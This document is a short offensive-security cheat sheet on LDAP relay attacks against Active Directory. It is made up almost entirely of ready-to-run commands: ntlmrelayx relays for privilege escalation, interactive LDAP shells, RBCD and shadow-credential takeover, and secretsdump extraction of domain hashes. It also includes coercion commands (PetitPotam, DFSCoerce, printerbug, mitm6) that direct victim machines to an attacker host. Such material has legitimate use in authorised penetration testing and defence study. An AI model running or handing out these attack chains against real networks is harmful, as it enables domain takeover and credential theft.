# To check for LDAP Signing in place:


`nxc.exe ldap <server> -u <username> -p <password> -M ldap-checker`
`python3 LdapRelayScan.py -method LDAPS -dc-ip <ip> -u <username> -p <password>`

https://github.com/zyn3rgy/LdapRelayScan 

# LDAP relay attacks

* Relay to enumerate information

`python3 ntlmrelayx.py -t ldap://<DC IP>`

* If relaying from SMB

`python3 ntlmrelayx.py -t ldap://<DC IP> -smb2support`

* Relay to escalate privileges. For example if relaying a DA 

`python3 ntlmrelayx.py -t ldap://<DC IP> --escalate-user <username> `

*  Interactive LDAP shell

`python3 ntlmrelayx.py -t ldaps://<DC IP> -i`

*  Add a computer to domain

`python3 ntlmrelayx.py -t ldaps://<DC IP> --add-computer <computername>`

* RBCD

`python3 ntlmrelayx.py -t ldaps://<DC IP> --delegate-access`
`getST.py -spn CIFS/<server name> '<computer you created>$ -impersonate <user to impersonate>`
`export KRB5CCNAME=<blah.ccache>`
`secretsdump.py -k -no-pass <dc>`

*Shadow Credential attack

`python3 ntlmrelayx.py -t ldaps://<DC IP> --shadow-credentials`
`python3 gettgtpkinit.py -cert-pfx <pfx> -pfx-pass <password <computer>$ <output.ccache>`
`export KRB5CCNAME=<output.ccache>`
python3 getnthash.py '<computer>$' -key <key>

* Remove MIC (NTLMv1), then perform RBCD attack

`python3 ntlmrelayx.py -t ldaps://<DC IP> --remove-mic -smb2support --delegate-access`
`getST.py -spn cifs/[RELAYED DC] -impersonate [DOMAIN ADMIN] [CREATED COMPUTER]':[PASSWORD]`


# Coercing LDAP to LDAP Relay

* PetitPotam/DFSCoerce/PrinterBug etc 

`python3 PetitPotam.py -u <username> -p <password> -d <domain name> <attackerhost> <victim>`
`python3 dfscoerce.py -u <username> -p <password> -d <domain name> -dc-ip <dc-ip> <attackerhost> <victim>`
`python printerbug.py <DOMAIN/USER:PASSWORD@TARGET> <attackerhost>`


* MITM6

`sudo mitm6 -d <domain> --ignore-nofqdn`

* WebClient

`python3 PetitPotam.py -u <username> -p <password> -d <domain name> <attackerhost>@80/abc <victim>`


# Useful links

* https://offsec.almond.consulting/ldap-relays-for-initial-foothold-in-dire-situations.html
* https://www.thehacker.recipes/ad/movement/ntlm/relay
* https://trustedsec.com/blog/a-comprehensive-guide-on-relaying-anno-2022 
* https://www.n00py.io/2022/10/practical-attacks-against-ntlmv1/

